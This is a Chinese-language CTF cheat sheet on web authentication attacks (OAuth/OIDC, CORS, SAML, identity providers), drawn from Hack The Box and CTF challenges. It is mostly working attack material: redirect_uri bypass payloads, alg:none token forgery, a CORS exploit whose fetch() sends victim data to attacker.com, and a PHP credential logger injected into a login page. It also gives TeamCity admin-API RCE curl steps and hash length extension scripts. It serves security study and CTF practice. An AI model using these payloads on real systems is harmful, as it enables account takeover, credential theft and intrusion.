# CTF Web - OAuth、SAML 与基础设施认证攻击

## 目录
- [OAuth/OIDC 利用](#oauthoidc-exploitation)
  - [开放重定向窃取 Token](#open-redirect-token-theft)
  - [OIDC ID Token 篡改](#oidc-id-token-manipulation)
  - [OAuth State 参数 CSRF](#oauth-state-parameter-csrf)
- [CORS 配置错误](#cors-misconfiguration)
- [Git 历史凭据泄露（Barrier HTB）](#git-history-credential-leakage-barrier-htb)
- [CI/CD 变量凭据窃取（Barrier HTB）](#cicd-variable-credential-theft-barrier-htb)
- [身份提供方 API 接管（Barrier HTB）](#identity-provider-api-takeover-barrier-htb)
- [SAML SSO 流程自动化（Barrier HTB）](#saml-sso-flow-automation-barrier-htb)
- [Apache Guacamole 连接参数提取（Barrier HTB）](#apache-guacamole-connection-parameter-extraction-barrier-htb)
- [投毒登录页面以收割凭据（Watcher HTB）](#login-page-poisoning-for-credential-harvesting-watcher-htb)
- [TeamCity REST API RCE（Watcher HTB）](#teamcity-rest-api-rce-watcher-htb)
- [利用 Base64 解码宽松性与参数覆盖绕过签名（BCTF 2016）](#base64-decode-leniency-and-parameter-override-for-signature-bypass-bctf-2016)
- [哈希长度扩展攻击（ASIS CTF 2017）](#hash-length-extension-attack-asis-ctf-2017)

关于 JWT/JWE token 攻击，请参见 [auth-jwt.md](auth-jwt.md)。关于通用认证绕过与访问控制，请参见 [auth-and-access.md](auth-and-access.md)。

## 现代 OAuth/OIDC 与基础设施补充（2025/2026）

### OAuth 邮箱规范化与别名混淆

应用可能将 `alice+debug@example.com` 视为独立身份，而提供方将其规范化为同一个账户。这在 Gmail 以及其他会转换 plus-addressing 或大小写折叠地址的提供方中尤为常见。

**检查：**
- 比较原始 token 与服务端用户记录
- 确保 `sub`/`oid` 是规范身份，而不是邮箱文本
- 在信任 `email` 作为唯一标识符之前，测试多个别名

### `redirect_uri` 精确匹配绕过

相当多的 SSO 漏洞是由重定向校验薄弱而非 token 签名不当造成的。常见的绕过方式是接受仅在主机名、路径规范化或子域名后缀上有所不同的回调。

**典型 payload：**
- `https://target.com/callback/../evil.com`
- `https://target.com.evil.com`
- 双重编码的主机部分
- 路径穿越或百分号编码反斜杠技巧

**最佳实践：** 将规范化后的重定向 URL 与精确的 origin/path 白名单比较，而不是做前缀或后缀检查。

### 跨租户的 state 与 nonce 重用

如果后端接受 `state` 或 `nonce` 却不将其绑定到特定的 `client_id`、浏览器会话或登录 challenge，那么攻击者就可以在另一个请求上下文中重放某个会话的 SSO 回调。

**寻找：**
- 即使 `client_id` 不同也接受回调
- 同一 `state` 值在多次登录尝试中被重用
- `nonce` 存在但未绑定到特定会话或 redirect URI

### 通过服务账户 token 接管 IdP API

身份提供方使用的服务账户或管理员 token 可能存储在 CI/CD 变量、应用配置或备份文件中。如果能获取，就可以用它修改用户注册、密码重置、MFA 状态，甚至 SAML 断言生成。

**快速检查：**
- 检查 CI/CD 变量、Git 历史和配置文件中的 OIDC/IdP 凭据
- 枚举管理 API 中的用户管理和密码重置端点
- 查看 MFA 是否设置为 `not_configured_action: skip`

### SAML 与 OIDC 回调投毒

回调可能缺失或忽略最终重定向中的 `RelayState`、`session_state` 或 `state`。这使攻击者能够将有效的登录响应串联到另一个用户或租户上下文中。

**防御建议：** 在签发会话之前，将所有回调参数绑定到原始请求并进行精确比较。

---

## OAuth/OIDC 利用

### 开放重定向窃取 Token
```python
# OAuth authorization with redirect_uri manipulation
# If redirect_uri validation is weak, steal tokens via open redirect
import requests

# Step 1: Craft malicious authorization URL
auth_url = "https://target.com/oauth/authorize"
params = {
    "client_id": "legitimate_client",
    "redirect_uri": "https://target.com/callback/../@attacker.com",  # path traversal
    "response_type": "code",
    "scope": "openid profile"
}
# Victim clicks → auth code sent to attacker's server

# Common redirect_uri bypasses:
# https://target.com/callback?next=https://evil.com
# https://target.com/callback/../@evil.com
# https://target.com/callback%23@evil.com  (fragment)
# https://target.com/callback/.evil.com
# https://target.com.evil.com  (subdomain)
```

### OIDC ID Token 篡改
```python
# If server accepts unsigned tokens (alg: none)
import jwt, json, base64

token = "eyJ..."  # captured ID token
header, payload, sig = token.split(".")
# Decode and modify
payload_data = json.loads(base64.urlsafe_b64decode(payload + "=="))
payload_data["sub"] = "admin"
payload_data["email"] = "admin@target.com"

# Re-encode with alg:none
new_header = base64.urlsafe_b64encode(json.dumps({"alg": "none", "typ": "JWT"}).encode()).rstrip(b"=")
new_payload = base64.urlsafe_b64encode(json.dumps(payload_data).encode()).rstrip(b"=")
forged = f"{new_header.decode()}.{new_payload.decode()}."
```

### OAuth State 参数 CSRF
```python
# Missing or predictable state parameter allows CSRF
# Attacker initiates OAuth flow, captures callback URL with auth code
# Sends callback URL to victim → victim's session linked to attacker's OAuth account

# Detection: Check if state parameter is:
# 1. Present in authorization request
# 2. Validated on callback
# 3. Bound to user session (not just random)
```

**关键洞察：** OAuth/OIDC（OpenID Connect）攻击通常针对 redirect_uri 校验（开放重定向 → token 窃取）、token 篡改（alg:none、JWKS 注入）或 state 参数 CSRF。始终使用路径穿越、fragment 注入和子域名技巧测试 redirect_uri。

---

## CORS 配置错误

```python
# Test for reflected Origin
import requests

targets = [
    "https://evil.com",
    "https://target.com.evil.com",
    "null",
    "https://target.com%60.evil.com",
]

for origin in targets:
    r = requests.get("https://target.com/api/sensitive",
                     headers={"Origin": origin})
    acao = r.headers.get("Access-Control-Allow-Origin", "")
    acac = r.headers.get("Access-Control-Allow-Credentials", "")
    if origin in acao or acao == "*":
        print(f"[!] Reflected: {origin} -> ACAO: {acao}, ACAC: {acac}")
```

```javascript
// Exploit: steal data via CORS misconfiguration
// Host on attacker server, victim visits this page
fetch('https://target.com/api/user/profile', {
    credentials: 'include'
}).then(r => r.json()).then(data => {
    fetch('https://attacker.com/steal?data=' + btoa(JSON.stringify(data)));
});
```

**关键洞察：** 当 `Access-Control-Allow-Origin` 反射 `Origin` 头并且 `Access-Control-Allow-Credentials: true` 时，CORS（跨源资源共享）可被利用。检查子域名匹配（`*.target.com` 接受 `evil-target.com`）、null origin 接受（`sandbox` iframe）以及前缀/后缀匹配缺陷。

---

## Git 历史凭据泄露（Barrier HTB）

在后续提交中删除的 secret 仍保留在 git 历史中。在完整的 diff 历史中搜索被删除的凭据：
```bash
git log --all --oneline
git show <first_commit>
# Search all history for a keyword across all branches:
git log -p --all -S "password"
```

**关键洞察：** `git log -p --all -S "keyword"` 会在每个提交的 diff 中搜索任意字符串，包括已删除的 secret。务必检查最初的提交和被移除的文件。

---

## CI/CD 变量凭据窃取（Barrier HTB）

CI/CD（持续集成/持续部署）变量设置中存储的 secret（API token、密码）可被项目管理员读取。这些通常是所连接服务（authentik、Vault、AWS）的管理员级 token。
```bash
# GitLab: Settings -> CI/CD -> Variables (visible to project admins)
# GitHub: Settings -> Secrets and variables -> Actions
# Jenkins: Manage Jenkins -> Credentials
```

**关键洞察：** CI/CD 变量经常包含具有提升权限的服务账户 token。GitLab 项目管理员可以读取所有 CI/CD 变量，其中可能包括身份提供方、密钥存储或云平台的 token。

---

## 身份提供方 API 接管（Barrier HTB）

利用身份提供方（authentik、Keycloak、Okta）的管理员 API token 接管任意用户账户。

**攻击链：**
1. 枚举用户：`GET /api/v3/core/users/`
2. 设置目标用户的密码：`POST /api/v3/core/users/{pk}/set_password/`
3. 检查认证流程阶段——如果 MFA（多因素认证）设置为 `not_configured_action: skip`，当未配置 MFA 设备时会自动跳过
4. 逐步通过认证流程（GET 启动阶段，POST 提交，跟随 302）

**关键洞察：** 身份提供方的管理员 token 是通往王国的钥匙。如果 MFA 阶段设置为 `not_configured_action: skip`，只要设置用户密码就足以完成完整的账户接管——无需绕过 MFA。

---

## SAML SSO 流程自动化（Barrier HTB）

当控制 IdP（身份提供方）凭据时，自动完成 Guacamole 等服务或内部应用的 SAML（安全断言标记语言）SSO 登录。

**步骤：**
1. 在服务端启动登录流程——从重定向中捕获 `SAMLRequest` + `RelayState`
2. 使用 IdP 进行认证（通过 API 或会话）
3. 将 IdP 签名的 `SAMLResponse` + 原始 `RelayState` 提交到服务回调
4. 从 state 参数重定向中提取认证 token

**关键洞察：** 在整个流程中保留 `RelayState`——它把回调与登录请求关联起来。不匹配的 `RelayState` 即使在 `SAMLResponse` 有效时也会导致认证失败。

---

## Apache Guacamole 连接参数提取（Barrier HTB）

Apache Guacamole 将 SSH 密钥、密码和连接详情存储在 MySQL 中。可通过数据库访问或已认证的 API token 提取它们：
```bash
# Via API with auth token
curl "http://TARGET:8080/guacamole/api/session/data/mysql/connections/1/parameters?token=$TOKEN"
# Returns: hostname, port, username, private-key, passphrase
```

```sql
-- Via MySQL directly
SELECT c.connection_name, cp.parameter_name, cp.parameter_value
FROM guacamole_connection c
JOIN guacamole_connection_parameter cp ON c.connection_id = cp.connection_id;
```

**关键洞察：** Guacamole 连接参数中包含明文 SSH 私钥和口令。一个 API token 或一次数据库访问就能暴露所有受管主机的凭据。

---

## 投毒登录页面以收割凭据（Watcher HTB）

向 Web 应用登录页面注入凭据记录器，以捕获明文密码：
```php
// Add after successful login check in index.php:
$f = fopen('/dev/shm/creds.txt', 'a+');
fputs($f, "{$_POST['name']}:{$_POST['password']}\n");
fclose($f);
```

等待自动化登录（bot、cron 脚本）。检查审计日志中频繁登录的用户——他们很可能拥有可被收割的硬编码凭据。

**关键洞察：** `/dev/shm/` 是任意用户可写、且大多数监控不可见的 tmpfs 挂载点。自动化服务（备份脚本、健康检查）通常按可预测的时间表使用高权限凭据进行认证。

---

## TeamCity REST API RCE（Watcher HTB）

利用 TeamCity 管理员凭据，通过构建步骤注入实现 RCE（远程代码执行）：
```bash
# 1. Create project
curl -X POST 'http://HOST:8111/httpAuth/app/rest/projects' \
  -u 'USER:PASS' -H 'Content-Type: application/xml' \
  -d '<newProjectDescription name="pwn" id="pwn"><parentProject locator="id:_Root"/></newProjectDescription>'

# 2. Create build config
curl -X POST 'http://HOST:8111/httpAuth/app/rest/projects/pwn/buildTypes' \
  -u 'USER:PASS' -H 'Content-Type: application/xml' \
  -d '<newBuildTypeDescription name="rce" id="rce"><project id="pwn"/></newBuildTypeDescription>'

# 3. Add command-line build step
curl -X POST 'http://HOST:8111/httpAuth/app/rest/buildTypes/id:rce/steps' \
  -u 'USER:PASS' -H 'Content-Type: application/xml' \
  -d '<step name="cmd" type="simpleRunner"><properties>
    <property name="script.content" value="cat /root/root.txt"/>
    <property name="use.custom.script" value="true"/>
  </properties></step>'

# 4. Trigger build
curl -X POST 'http://HOST:8111/httpAuth/app/rest/buildQueue' \
  -u 'USER:PASS' -H 'Content-Type: application/xml' \
  -d '<build><buildType id="rce"/></build>'

# 5. Read build log for output
curl 'http://HOST:8111/httpAuth/downloadBuildLog.html?buildId=ID' -u 'USER:PASS'
```

**关键洞察：** 如果构建代理以 root 运行，所有构建步骤都会以 root 执行。用 `ps aux` 检查构建代理进程的所有者。TeamCity REST API 提供完整的项目/构建管理能力——管理员凭据 = RCE。

---

## 利用 Base64 解码宽松性与参数覆盖绕过签名（BCTF 2016）

服务器对订单字符串进行 RSA 签名，然后解析以 `&` 分隔的参数。Python 的 `b64decode()` 会静默忽略非 base64 字符。在 base64 签名后追加 `&price=0` 即可同时利用这两种行为：

```python
# Original signed order: "item=widget&price=100"
# Server returns: base64(RSA_sign(order)) as signature

# Attack: append &price=0 after the signature
# b64decode("VALID_SIG_BASE64&price=0") silently ignores "&price=0"
# But the parameter parser sees: item=widget&price=100&price=0
# Last value wins: price=0
```

**关键洞察：** 被签名的内容（签名前的内容）与被解析的内容（包含签名后数据的完整字符串）之间存在差异，而 base64 对非字母表字符的容忍使这种差异得以利用。任何将已签名数据与未签名参数拼接并使用宽松 base64 解码的系统都存在漏洞。防御方法：对将被解析的确切字节进行签名校验，而不是只校验其子集。

---

## 哈希长度扩展攻击（ASIS CTF 2017）

*另请参见 [ctf-crypto/modern-ciphers-2.md — 哈希长度扩展攻击（PlaidCTF 2014）](../ctf-crypto/modern-ciphers-2.md#hash-length-extension-attack-plaidctf-2014)，其中包含该原语的经典密码学 writeup。*

**模式：** 用作 `MAC = H(secret || message)` 的 Merkle-Damgård 哈希函数（MD5、SHA-1、SHA-256）容易受到长度扩展攻击。给定 `H(secret || message)` 和 `secret` 的长度，攻击者无需知道 secret 就能计算出 `H(secret || message || padding || extension)`。原始摘要末尾的内部哈希状态足以继续哈希。

```python
# Vulnerable MAC construction:
import hashlib
mac = hashlib.sha256(secret + message).hexdigest()
# Server sends: mac + message to client, verifies by recomputing H(secret || message)

# Attack: extend the message without knowing the secret
# hashpumpy does the heavy lifting:
import hashpumpy

original_mac = "a1b2c3..."     # known hash
original_msg = b"user=alice"   # known message
secret_len   = 16              # known or brute-forced (try 1-100)
extension    = b"&admin=true"  # data to append

new_mac, new_msg = hashpumpy.hashpump(
    original_mac,   # original hexdigest
    original_msg,   # original data (without secret)
    extension,      # data to append
    secret_len      # secret length
)

# new_msg = original_msg + padding + extension
# new_mac = valid H(secret || new_msg) without knowing secret
```

```bash
# Alternative: hash_extender tool
hash_extender \
    --data "user=alice" \
    --secret-min 1 --secret-max 50 \
    --append "&admin=true" \
    --signature "a1b2c3..." \
    --format sha256

# Or: manual Python with hashpumpy, brute-force secret length
for length in range(1, 101):
    new_mac, new_msg = hashpumpy.hashpump(orig_mac, orig_msg, extension, length)
    r = requests.get(url, params={"data": new_msg.hex(), "mac": new_mac})
    if "success" in r.text:
        print(f"Secret length: {length}, Flag: {r.text}")
        break
```

**填充结构：** 在原始消息与扩展内容之间，哈希算法会插入其标准填充：
```text
original_msg || 0x80 || 0x00...0x00 || length_in_bits (8 bytes big-endian)
```
该填充是 `new_msg` 的一部分——服务器会原样校验它。

**易受攻击的算法：** MD5、SHA-1、SHA-224、SHA-256、SHA-384、SHA-512（均为 Merkle-Damgård）。**不受影响：** HMAC（使用两轮独立哈希）、SHA-3/Keccak（海绵结构）、BLAKE2/3。

**关键洞察：** 任何以 `H(secret || data)` 形式使用、未采用 HMAC 构造的 Merkle-Damgård 哈希都会在消息边界泄露内部状态，从而允许任意消息扩展。使用 `hashpumpy` 或 `hash_extender`。如果 secret 长度未知，可对其暴力枚举（在 CTF 中 1-100 是合理的范围）——有效的扩展会产生服务器接受的 MAC。
